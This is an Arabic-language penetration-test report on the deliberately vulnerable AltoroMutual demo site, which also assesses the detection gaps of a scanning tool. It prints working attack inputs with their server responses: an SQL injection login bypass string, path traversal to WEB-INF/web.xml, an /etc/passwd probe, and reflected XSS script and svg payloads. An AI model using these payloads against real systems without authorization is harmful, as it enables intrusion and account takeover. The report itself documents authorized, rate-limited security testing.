# التقرير النهائي — AltoroMutual (demo.testfire.net:8080)

**التاريخ:** 2026-10-29 · **الجولات:** 5 محاولات (حد أقصى) · **الوضع:** read-only
إلا 3 طلبات POST على `/doLogin` بإذن صريح · **pacing:** 1 طلب/ثانية، `burst=1`،
`inflight=1` · **صفر 429/403 · صفر OAST.**

**الحكم النهائي: 6 ثغرات مؤكدة بدليل تنفيذ فعلي + HTML injection محدود، بنود
مفحوصة ومرفوضة، و4 بنود مفتوحة (إذن mutation أو قدرة ناقصة).** كل تأكيد تحت مبني
على طلب محفوظ ورد محفوظ — مفيش "playbook matched" ولا استنتاج من الاسم.

---

## 1. جدول التغطية النهائي

| # | الثغرة | المسار | الشدة | الدليل |
|---|---|---|---|---|
| 1 | **SQL injection → auth bypass** | `POST /doLogin` | **حرجة** | control: `302 → login.jsp` · payload: `302 → /bank/main.jsp` + `Set-Cookie: JSESSIONID` جديد |
| 2 | **Path traversal / file read (CWE-22)** | `GET /index.jsp?content=` | **عالية** | `../WEB-INF/web.xml` → 200 · 14471 بايت · `<servlet-name>AltoroAPI</servlet-name>` · والملف مباشرة → 404 |
| 3 | **Reflected XSS** | `GET /search.jsp?query=` | **عالية** | `<script>udjat(2)</script>` رجع **خام** جوه `<p>No results…` (وكذلك `<svg onload=…>`) |
| 4 | **Reflected XSS** | `GET /util/serverStatusCheckService.jsp?HostName=` | **عالية** | `Content-Type: text/html` · الجسم فيه `<script>` و`<svg onload>` **خام** |
| 5 | **API spec exposure** | `GET /swagger/properties.json` | **منخفضة/متوسطة** | 200 · OpenAPI 2.0 · `basePath: /api` · `/transfer`, `/admin/addUser`, `/admin/changePassword` … |
| 6 | **Clickjacking (CWE-1021)** | `GET /login.jsp` | **متوسطة** | Playwright: اتحمّل كامل جوه iframe من أصل مختلف · `XFO`/`CSP` غائبين · صفر frame-buster |
| — | HTML injection محدود (مش XSS) | `GET /index.jsp?content=` | منخفضة | `<b>` خام، لكن `<script>`/`<svg>` **متفلترين** |

**التصحيح المهم:** الادّعاء الأول كان "XSS ×3". الفحص النهائي أثبت إن
`index.jsp?content` بيسقط الوسوم التنفيذية (200/6853 بايت، صفر انعكاس)، فالوسم
`<b>` الخام = HTML injection فقط. **الرقم النهائي: XSS ×2، مش ×3.**

---

## 2. الـ87 endpoint — إيه اللي اتفحص فعلًا

الـ87 صف مش 87 صفحة: **48 مسار مميّز**، والباقي متغيرات query.

| الفئة | العدد | التفاصيل |
|---|---|---|
| صفوف endpoints | **87** | 87 capture · 87 صف |
| مسارات مميّزة | **48** | 20 مسار وظيفي + 28 أصل ساكن |
| متغيرات query | 39 | 37 `index.jsp?content=` + `disclaimer?url` + `survey?step` |
| صور/أصول ساكنة | 28 | 25 صورة + `style.css` + `subscribe.swf` + تقرير PDF |
| فورمات مستخرجة | 54 | `endpoint_forms` |
| بارامترات مسجّلة | 43 صف | 5 أزواج (path, name) فريدة — تكرار معروف |
| الاقتراحات | 13 | sqlmap 1 · dalfox 9 · open-redirect 1 · login-throttle 1 · lfi 1 |

**توزيع الردود:** 200 ×78 · 404 ×5 · 302 ×2 · 405 ×2.

### المسارات الوظيفية الـ20 (كلها اتفحصت)

| المسار | الحالة | ملاحظة |
|---|---|---|
| `/index.jsp` (+37 `content=`) | 200 | traversal + HTML injection |
| `/search.jsp?query=` | 200 | **XSS مؤكد**، صفر SQLi |
| `/login.jsp` | 200 | فورم uid/passw، بلا هيدرات حماية |
| `/doLogin` | 302 (GET) | **SQLi مؤكد عبر POST** |
| `/status_check.jsp` | 200 | بتحتوي `checkSiteStatus()` → endpoint مش في الـcrawl |
| `/feedback.jsp`, `/sendFeedback` | 200 / 405 | POST فقط — مفتوح |
| `/subscribe.jsp`, `/doSubscribe` | 200 / 405 | POST فقط — مفتوح |
| `/survey_questions.jsp?step=` | 200 | صفر انعكاس |
| `/Privacypolicy.jsp?sec=&template=` | 404 | فحص LFI رجع 404 — مرفوض |
| `/default.jsp?content=` | 404 | — |
| `/disclaimer.htm?url=` | 200 | صفر Location — open redirect مرفوض |
| `/swagger/index.html` | 200 | UI |
| `/admin/clients.xls` | 302 → login | محمي |
| `/cgi.exe` | 404 | — |
| `/high_yield_investments.htm`, `/retirement.htm` | 200 | صفحات ساكنة |
| `/inside_points_of_interest.htm` | 404 | — |
| `/my documents/JohnSmith/…/grouplife.htm` | 404 | مسار غريب، مفيش محتوى |

### endpoints اتكشفت يدويًا و**مش** في الـ87

| المسار | الحالة | ليه مهم |
|---|---|---|
| `/util/serverStatusCheckService.jsp?HostName=` | 200 · XSS | مش موجود في أي `<a href>` — ظهر جوه inline JS |
| `/swagger/properties.json` | 200 · spec | الـUI كان مسجّل، الـspec نفسه لأ |
| `/api/account` · `/api/account/800000` · `/api/feedback/1` | **401** | محمي — مفيش تجاوز |

---

## 3. الأدلة الكاملة لكل تأكيد

### 3.1 SQLi → auth bypass (`POST /doLogin`)

| الطلب | الرد |
|---|---|
| `uid=udjat_probe&passw=udjat_probe` (control) | **302** · `Location: login.jsp` · مفيش جلسة جديدة |
| `uid=' OR '1'='1&passw=x` | **302** · `Location: login.jsp` — مطابق للـcontrol |
| `uid=' OR 1=1-- &passw=x` | **302** · `Location: /bank/main.jsp` · `Set-Cookie: JSESSIONID=…` |

الفرق مش في الـstatus، في الـ**Location**: `login.jsp` (فشل) مقابل
`/bank/main.jsp` (دخول). الـpayload الأول فشل لأن شرط كلمة السر لازم يتقطع
بتعليق. **3 POSTs فقط**، كلهم مسجّلين في `mutations.log`؛ الجلسة الناتجة
**ما استُخدمتش** لأي طلب بعد الـredirect.

### 3.2 Path traversal (`/index.jsp?content=`)

```
GET /index.jsp?content=../WEB-INF/web.xml   -> 200 · 14471 بايت
  <servlet-name>AltoroAPI</servlet-name>
  <servlet-class>org.glassfish.jersey.servlet.ServletContainer</servlet-class>

GET /WEB-INF/web.xml (مباشر)                -> 404 · 6922 بايت · مفيش <web-app
GET /index.jsp?content=../../../../etc/passwd -> 500
```

المحتوى مش قابل للخطأ: أسماء servlets وclass names حقيقية، والملف محمي مباشرة.
القراءة محصورة تحت جذر الـwebapp (مفيش `/etc/passwd`)، وده حدّ حقيقي موثّق.

### 3.3 Reflected XSS (`/search.jsp?query=`)

```html
<h1>Search Results</h1>
<p>No results were found for the query:<br /><br />
<script>udjat(2)</script>
```

نفس النتيجة مع `<svg onload=udjat(2)>` — الصفحة بترجع `text/html` والوسم خام.

### 3.4 Reflected XSS (`/util/serverStatusCheckService.jsp?HostName=`)

```
Content-Type: text/html;charset=ISO-8859-1

{ "HostName": "<script>udjat(3)</script>", "HostStatus": "OK" }
```

الـendpoint نفسه بيقول `text/html`، فالمتصفح بيفسّر الجسم كـHTML مش JSON →
السكربت بيتنفّذ. `<svg onload=…>` كذلك رجع خام. **الـendpoint مش مربوط من أي
رابط** — اتلقى من `checkSiteStatus()` في `/status_check.jsp`.

### 3.5 Swagger spec مكشوف

`GET /swagger/properties.json` → 200 `application/json` بدون مصادقة، OpenAPI 2.0
basePath `/api`، وفيه `/account/{accountNo}`, `/account/{accountNo}/transactions`,
`/transfer`, `/admin/addUser`, `/admin/changePassword`, `/feedback/{feedbackId}`.
الـAPI نفسه محمي: كل `/api/*` → **401**.

### 3.6 HTML injection (`/index.jsp?content=`)

`<b>udjat</b>` → `<p>Failed due to The requested resource (/static/<b>udjat</b>) …`
لكن `<script>` و`<svg onload>` → الصفحة الافتراضية (6853 بايت) بدون انعكاس.
**مش XSS** — مفيش تنفيذ مثبت.

---

## 4. المفحوص والمرفوض بدليل

| الفحص | النتيجة | الحكم |
|---|---|---|
| Session fixation (`JSESSIONID` مزوّر) | السيرفر أصدر ID جديد ولم يتبنَّ القيمة | **مرفوض** |
| CRLF في `HostName` | الـCRLF اتشال — مفيش header splitting | **مرفوض** |
| Open redirect `disclaimer.htm?url=` | 200 · مفيش `Location` ولا انعكاس للرابط | **مرفوض** |
| LFI `Privacypolicy.jsp?template=` | 404 (الصفحة نفسها) | **مرفوض** |
| SQLi `search.jsp?query=test'` | 200 · فرق بايت واحد (علامة الاقتباس) · صفر error | **مرفوض** |
| API auth bypass | `/api/*` → 401 حتى مع `Bearer null` | **مرفوض** |
| `/admin/` و`/admin/clients.xls` | 302 → `login.jsp` | **محمي** |
| `/cgi.exe`, `/default.jsp`, `/inside_points_of_interest.htm` | 404 | **غير موجود** |
| Clickjacking | كان دليل headers فقط | **اتأكد لاحقًا بـPlaywright** — انظر §8.5 |
| Cookie hygiene | `Path=/; HttpOnly` بلا `Secure`/`SameSite` | **ملاحظة** (الموقع HTTP أصلًا) |

---

## 5. المفتوح — وليه

| البند | اللي بيمنعه | الحل المقترح |
|---|---|---|
| `POST /sendFeedback` (حقل `cfile` مخفي = `comments.txt`) | **mutation** — كتابة ملف؛ محتاج إذن منفصل | طلب واحد بمسار canary + قراءة الناتج، بإذن صريح |
| `/transfer`, `/admin/addUser`, `/admin/changePassword` | 401 + **mutation** مالية/إدارية | خارج النطاق بدون حساب مصرّح؛ يتسجّل كسطح هجوم من الـspec |
| قراءة ملفات أعمق (`WEB-INF/classes`, `web.xml` كامل) | read-only لكن مش منفّذة | GET واحد لكل مرشح؛ مش محتاج إذن mutation |
| `tech_fingerprint` / `js_analysis` = 0 | `httpx`/`katana` مش مثبتين على ويندوز | تشغيل على Kali بنفس الأمر |

---

## 6. الأداة مقابل الحقيقة

| الحقيقة | حكم الأداة | التصنيف |
|---|---|---|
| XSS `search.jsp?query` | dalfox على نفس البارامتر (بعد إصلاح الـqueue) | ✅ TP |
| SQLi/auth `doLogin` | `login-throttle` — مش SQLi | ❌ FN |
| Path traversal `content` | مفيش أي اقتراح (`_LFI_INPUTS` اسمية) | ❌ FN |
| XSS `util/…StatusCheckService.jsp` | الـendpoint مش في الـcrawl | ❌ FN |
| Swagger spec | مفيش كشف spec | ❌ FN |
| LFI `Privacypolicy.jsp?template` | اقتراح `lfi-traversal-probe` على صفحة 404 | ⚠️ FP |
| XSS `index.jsp?content` | dalfox (انعكاس صح، تنفيذ غير مثبت) | ⚠️ إشارة جزئية |

الأداة ما أنتجتش **أي** finding أمني مؤكد على Altoro (كل الـ101 finding INFO:
87 endpoint + 12 param + host + cookie). كل التأكيدات فوق من فحص مستقل
read-only، والأداة استُخدمت للـrecon والمقارنة.

---

## 7. الفجوات الثلاث المؤكدة (مفصّلة في ROADMAP)

| # | الفجوة | الأولوية | الإصلاح العام |
|---|---|---|---|
| **G-1** | فحص LFI/traversal بالاسم مش بالدليل | **P0** | baseline + control + marker (`<web-app` / `root:x:0:`) لكل بارامتر، بدون قايمة أسماء |
| **G-2** | endpoints من inline JS مش مكتشفة | **P0** | استخراج نصي من `<script>` + `fetch`/`XHR`/`action`، فلترة scope، بدون JS engine |
| **G-3** | Swagger/OpenAPI spec — **اتصلح جزئيًا** | **P1** | الـplaybook `opencode2-api-doc-exposure` موجود واشتغل على الspec بعد ما katana كشفه؛ المتبقي إن الـcrawler المدمج ما بيوصلش للspec |
| **G-4** | `tech_fingerprint` أعمى للبورت | ✅ اتصلح | `_probe` بياخد `base_url` أولًا — r3 سجّل `Apache-Coyote/1.1` |
| **G-5** | `js_analysis` أعمى للبورت + أمر katana | ✅ اتصلح | `_base_for` من `base_url`، gateway + `-proxy`/`-dr`، و`-kf all` — r3: 9 findings · done |
| **G-6** | `httpx` محجوب بالـbudget gate | 🔁 شق النقل اتصلح | profile bounded بـ`-http-proxy` loopback؛ الـacceptance متشالش (لسه فاضي) |
| G-7 | `arjun` مش متثبت على Kali | بيئة | تثبيته أو قبول الـminer المدمج |
| G-8 | URLs مشوهة من JS | **P2** | فلتر شكل/طول المسار قبل التسجيل |
| G-9 | Banner collision في اقتراحات CVE | ✅ **اتصلح** | `_tech_products` + `_tech_product_conflict`: `Apache-Coyote` = Tomcat فقط. r3: 20 → 16 اقتراح، صفر إضافات — [G9-BANNER-FP-FIX.md](G9-BANNER-FP-FIX.md) |
| G-11 | مطابقة إصدار الـCVE من البانر | **P2** | المنتج بقى صح، لكن بانر 2.4.50 لسه ممكن يطابق CVE الخاص بـ2.4.49 |
| G-10 | تكرار صفوف endpoints | P2 | 193 صف مقابل 190 مسار (js + crawler) |

الثالثة اتأكدت على هدف حي، فهي أعلى من البنود النظرية القديمة (TF-9/10/11
اتدمجوا فيها). كل حل لازم يعدّي اختبار وحدة على fixture محلي قبل أي قياس حي.

---

## 8. سجل المحاولات (5/5)

| المحاولة | النتيجة | السبب/الإصلاح |
|---|---|---|
| 1 | **0 endpoints** | البورت ضاع في `parse_target_input` → إصلاح `scope_url` (9/9 اختبارات) |
| 2 | **0 endpoints** | فلترة الـhosts بـ`is_in_scope(bare host)` → إصلاح discovery filter + `base_url` (16/16) |
| 3 | **87 endpoint · 22 اقتراح** | أول وصول حقيقي. XSS `search` تأكد يدويًا؛ SQLi GET صفر إشارة |
| 4 | **87 endpoint · 13 اقتراح** | إصلاح dedupe/الفئات (10/10 + 253 اختبار). POSTان: `' OR '1'='1` = control |
| 5 | **3 ثغرات جديدة** | traversal، XSS على endpoint مخفي، Swagger؛ POST الثالث = auth bypass |

### 8.5 إعادة التشغيل من الأول على Kali (2026-10-29)

`testfire-kali-r1` / scan 1 · scope `http://demo.testfire.net:8080` · rate=1/s ·
18 دقيقة · **partial**. نفس الهدف، نفس الكود، بيئة مختلفة:

| المقياس | ويندوز | **Kali** |
|---|---|---|
| endpoints | 87 | **190** (188 صالح) |
| findings | 101 | **203** |
| suggestions | 13 | **15** |
| tech / js | 0 / 0 | **0 / 0** |
| crawl | المدمج | **المدمج + katana** (88 مسار Swagger) |

**الجديد:** `/swagger/properties.json` اتكشف بفضل katana، والـplaybook
`opencode2-api-doc-exposure` اشتغل عليه (اقتراح) — يعني الكاشف موجود، والفجوة
كانت الاكتشاف. واتأكد **clickjacking** بـPlaywright.

**ليه كانوا 0:** `httpx` متثبت لكنه محجوب بالـbudget gate (exit 126، والتحذير
**بدون** "not on PATH")، و`tech_fingerprint`/`js_analysis` بيخمّنوا بورت 80/443
وبيتجاهلوا 8080. `arjun` مش متثبت. وفي `js_analysis` كان فيه عيب تالت: `-kf -fx`
خلّى katana يفسّر `-fx` كقيمة لـ`-kf` ويخرج بـ2.

**بعد الإصلاح (r2/r3):** tech = **`Apache-Coyote/1.1`**، js = **9 findings
(status=done، بلا تحذير)**، 193 صف/190 مسار مميز، **20 اقتراح**. مفيش finding
سيرفر جديد. التفاصيل في [KALI-REDO-2026-10-29.md](KALI-REDO-2026-10-29.md).

**بعد إصلاح G-9:** الـ4 اقتراحات الغلط (Superset/httpd/Struts/server-status)
اختفت، والـ14 صف bridge + الاقتراح العام + Swagger ثابتين → **16 اقتراح**،
صفر إضافات. الدليل: [G9-BANNER-FP-FIX.md](G9-BANNER-FP-FIX.md).

**الاختبارات:** 2465 اختبار كامل (4 مجموعات) بعد إصلاح المرحلة 2 · 253 اختبار
على الملفات المتأثرة بعد إصلاح الـqueue · **13/13** جديدة لـG-9 + **190**
اختبار متأثر + **81** إضافي — صفر regression.

**الطلبات:** 5 جولات، 3 POSTs فقط (كلها في `mutations.log`)، صفر 429/403،
صفر OAST. `param_discovery` استغرق ~10–12 دقيقة/جولة عند 1 req/s (TF-3 مفتوح).

---

## 9. الحالة النهائية

- **مؤكد (6):** SQLi/auth bypass · path traversal/file read · reflected XSS ×2 ·
  Swagger spec exposure · clickjacking.
- **جزئي (1):** HTML injection على `index.jsp?content` (مش XSS).
- **مرفوض (7):** fixation · CRLF · open redirect · LFI Privacypolicy · SQLi search ·
  API bypass · admin access.
- **مفتوح (4):** `sendFeedback` (إذن) · transfer/admin (401+إذن) · قراءة ملفات
  أعمق · `httpx -td` (محتاج live acceptance — G-6). والـtech/JS بقوا شغالين
  بالفعل عبر الـbanner وPython/katana.

**الجولة مقفولة:** مفيش payload معلّق على path traversal ولا mutation غير منفّذة.
الخطوة التالية المنطقية هي G-1 ثم G-2 ثم G-3، وبعدها إعادة قياس على Altoro
وDVWA/ginandjuice في نفس الدورة.

---

## 10. الملفات

`labs/real-world/tf-r1/ATTEMPT-1..5.md` · `attempt*.log` · `mutations.log` ·
`dologin-sqli*.json` · `swagger-properties.json` · `sweep-pages.json` ·
`KALI-REDO-2026-10-29.md` · `CLICKJACKING-EVIDENCE.md` · `kali-scan-1.json` ·
`labs/duo-round5/ROADMAP.md` (G-1..G-3) · `app/scan.py` (scope_url + bridge) ·
`app/collectors/crawler.py`, `crawl_modes.py`, `param_discovery.py` ·
`tests/test_port_target_scope.py` · `tests/test_bridge_queue.py`.

لا push. commits منفصلة لكل مرحلة.
